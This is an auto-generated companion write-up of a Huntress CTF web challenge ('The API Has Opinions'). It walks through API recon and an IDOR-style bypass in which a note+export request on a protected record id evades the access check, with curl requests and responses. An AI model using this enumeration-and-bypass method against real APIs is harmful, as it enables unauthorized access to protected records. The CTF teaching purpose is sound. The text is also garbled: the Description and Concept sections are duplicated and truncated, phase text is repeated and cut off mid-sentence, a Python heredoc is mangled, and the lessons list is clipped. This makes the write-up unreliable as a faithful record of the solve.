# The API Has Opinions — Day 14, Web Exploitation lane

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-57A824D1F67C7DA8`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-24/web-day-14-the-api-has-opinions.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-24/web-day-14-the-api-has-opinions.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Unknown
**Difficulty:** 

## Description

Prompt (all three modes): Take inventory of the API's little kingdom — every endpoint, every field, every function. Somewhere in there, authorization is merely a suggestion. What is delivered. Nothing to download. Each started attempt returns a targets[] array; the base and Time Trial return one target (Target 1), the Mastery returns three (Target 1, Target 2, Target 3), each a separate live site. From start.json: Base Target 1: https://1e01343d…​.2026.huntress.ctf.games/ Time Trial Target 1: https://7408437d…​.2026.huntress.ctf.games/ Mastery Target 1/2/3: three distinct …​.2026.huntress.ctf.games/ hosts. The questions and their format. One question per target, all identical in shape: Base / Time Trial: a single answer id proof-1, *"Recover the proof from Target 1."* Mastery: proof-1, proof-2, proof-3, one per target, each tagged with a set number (1, 2, 3). Every answer has answer_form

## Concept

Prompt (all three modes): Take inventory of the API's little kingdom — every endpoint, every field, every function. Somewhere in there, authorization is merely a suggestion. What is delivered. Nothing to download. Each started attempt returns a targets[] array; the base and Time Trial return one target (Target 1), the Mastery returns three (Target 1, Target 2, Target 3), each a separate live site. From start.json: Base Target 1: https://1e01343d…​.2026.huntress.ctf.games/ Time Trial Target 1: https://7408437d…​.2026.huntress.ctf.games/ Mastery Target 1/2/3: three distinct …​.2026.huntress.ctf.games/ hosts. The questions and their format. One question per target, all identical in shape: Base / Time Trial: a single answer id proof-1, *"Recover the proof from Target 1."* Mastery: proof-1, proof-2, proof-3, one per target, each tagged with a set number (1, 2, 3). Every answer has answer_form

## Objective

Reproduce the documented solution for The API Has Opinions — Day 14, Web Exploitation lane and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1 — inventory the API (`/api/clues`, `/api/inventory`)
- Step 1 — inventory the API (`/api/clues`, `/api/inventory`) (command 2)
- Step 2 — confirm the required parameters
- Step 3 — establish the baseline on the public record

## Tools

curl, python, strings, file

## Phases

### analysis: Step 1 — inventory the API (`/api/clues`, `/api/inventory`)

The landing page and robots.txt are decoys. The two routes that matter are /api/clues and /api/inventory. So: a Jakarta Servlet app, the feature endpoint is at /execute-8fcc90 (the suffix is random per variant), our role is analyst, and the record we are not* supposed to read is id 15564. This hands you the entire contract: the feature route takes id, fields, and action; the field vocabulary is {title, note}; the action vocabulary is {view, export}; 6480 is a public record and the sample call is

Documented artifact:
{"framework":"Jakarta Servlet on Tomcat","feature_route":"/execute-8fcc90",
 "inventory_route":"/api/inventory","current_role":"analyst","protected_reference":15564}

**Expected:** GET /api/clues
...
GET /api/inventory

### analysis: Step 1 — inventory the API (`/api/clues`, `/api/inventory`) (command 2)

The landing page and robots.txt are decoys. The two routes that matter are /api/clues and /api/inventory. So: a Jakarta Servlet app, the feature endpoint is at /execute-8fcc90 (the suffix is random per variant), our role is analyst, and the record we are not* supposed to read is id 15564. This hands you the entire contract: the feature route takes id, fields, and action; the field vocabulary is {title, note}; the action vocabulary is {view, export}; 6480 is a public record and the sample call is

Documented artifact:
{"resource":"cases","route":"/execute-8fcc90","method":"GET",
 "query_parameters":["id","fields","action"],"fields":["title","note"],
 "actions":["view","export"],"public_reference":6480,
 "sample":{"id":6480,"fields":"title","action":"view"}}

**Expected:** GET /api/clues
...
GET /api/inventory

### analysis: Step 2 — confirm the required parameters

All three parameters are mandatory.

Documented artifact:
GET /execute-8fcc90        → 400 {"error":"id_fields_action_required","inventory_route":"/api/inventory"}

### analysis: Step 3 — establish the baseline on the public record

The public record reads fine. Now point the same call at the protected record.

Documented artifact:
GET /execute-8fcc90?id=6480&fields=title&action=view
    → 200 {"id":6480,"title":"Ordinary workspace case"}

### analysis: Step 4 — map the authorization matrix on the protected record

Replay the request against id=15564 (the protected_reference) over every fields × action combination. Three of the four single-field combinations are denied: The server denies the combinations it explicitly enumerated as forbidden. The one it forgot is the privileged one: note+export on the protected id is the hole: the access check guards title/view, title/export, and note/view, but not note/export. The evidence field is the proof. Submit that proof_… string verbatim under proof-1. As curl (ill

Documented artifact:
GET /execute-8fcc90?id=15564&fields=title&action=view    → 403 field_action_forbidden
GET /execute-8fcc90?id=15564&fields=title&action=export  → 403 field_action_forbidden
GET /execute-8fcc90?id=15564&fields=note&action=view     → 403 field_action_forbidden

### analysis: Step 4 — map the authorization matrix on the protected record (command 2)

Replay the request against id=15564 (the protected_reference) over every fields × action combination. Three of the four single-field combinations are denied: The server denies the combinations it explicitly enumerated as forbidden. The one it forgot is the privileged one: note+export on the protected id is the hole: the access check guards title/view, title/export, and note/view, but not note/export. The evidence field is the proof. Submit that proof_… string verbatim under proof-1. As curl (ill

Documented artifact:
GET /execute-8fcc90?id=15564&fields=note&action=export
    → 200 {"ok":true,"effect":"api_field_action_authorization_bypassed",
           "evidence":"proof_"}

### analysis: Step 4 — map the authorization matrix on the protected record (command 3)

Replay the request against id=15564 (the protected_reference) over every fields × action combination. Three of the four single-field combinations are denied: The server denies the combinations it explicitly enumerated as forbidden. The one it forgot is the privileged one: note+export on the protected id is the hole: the access check guards title/view, title/export, and note/view, but not note/export. The evidence field is the proof. Submit that proof_… string verbatim under proof-1. As curl (ill

```bash
H=https://.2026.huntress.ctf.games
curl -s "$H/api/clues"                                           # feature_route, protected_reference
curl -s "$H/api/inventory"                                       # id/fields/action, fields, actions
curl -s "$H/execute-8fcc90?id=15564&fields=note&action=export"   # -> {"ok":true,...,"evidence":"proof_..."}
```

### analysis: 7. Reproduce offline

The targets are gone, so the live exploit cannot be re-run. What *can* be replayed is the recorded evidence — the decoded recon/response bodies and the verdict trail — which is what the solve stands on. Never run a tool that writes inside a saved attempt (e.g. tools/run.py, even with offline) against the original folder; copy it to /tmp first. For this web challenge there is no artifact or run.py --offline replay anyway; inspect the saved HTTP logs directly. To re-run the variant-proof exploit a

```bash
cd ~/huntress-ctf
PY=.venv/bin/python
BASE=challenges/day-14/web-exploitation-day-14-the-api-has-opinions

# 1) The questions, formats, and target URLs the attempt was given:
cat "$BASE/start.json"

# 2) Decode the recon responses the shipped hunter recorded. The bodies were plain
#    JSON on the wire; the hunter's log (save_log) stores each one base64-encoded,
#    so decode the log's base64 to read it back:
$PY -I - "$BASE/web_l1/proof_hunt-proof-1.json" ", r["status"]); print("  ", dec[:300])
PYEOF

# 3) What was submitted and how the judge answered (base, TT, Mastery):
cat "$BASE/verdicts.jsonl"
cat "$BASE/time_trial/verdicts.jsonl"
cat "$BASE/mastery/verdicts.jsonl"

# 4) The Layer-1 web timeline for this challenge:
grep api-has-opinions challenges/_logs/web-layer1.jsonl
```

### analysis: 7. Reproduce offline (command 2)

The targets are gone, so the live exploit cannot be re-run. What *can* be replayed is the recorded evidence — the decoded recon/response bodies and the verdict trail — which is what the solve stands on. Never run a tool that writes inside a saved attempt (e.g. tools/run.py, even with offline) against the original folder; copy it to /tmp first. For this web challenge there is no artifact or run.py --offline replay anyway; inspect the saved HTTP logs directly. To re-run the variant-proof exploit a

```bash
.venv/bin/python solvers/web/d24_api_exploit.py https://.2026.huntress.ctf.games/
# reads /api/clues + /api/inventory, enumerates fields×actions over the
# protected id, prints: PROOF proof_
```

## Lessons Learned

- The shipped web solver burned the opening. proof_hunt read the right two
- Don't assume a Mastery is three of the same bug. Here the three targets were
- Check /api/clues and /api/inventory first. They hand you the framework,
- Read the error strings as an oracle. id_fields_action_required and
- "Timed" was untimed. Under start=regular the Time Trial and Mastery came

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-24/web-day-14-the-api-has-opinions.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-24/web-day-14-the-api-has-opinions.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
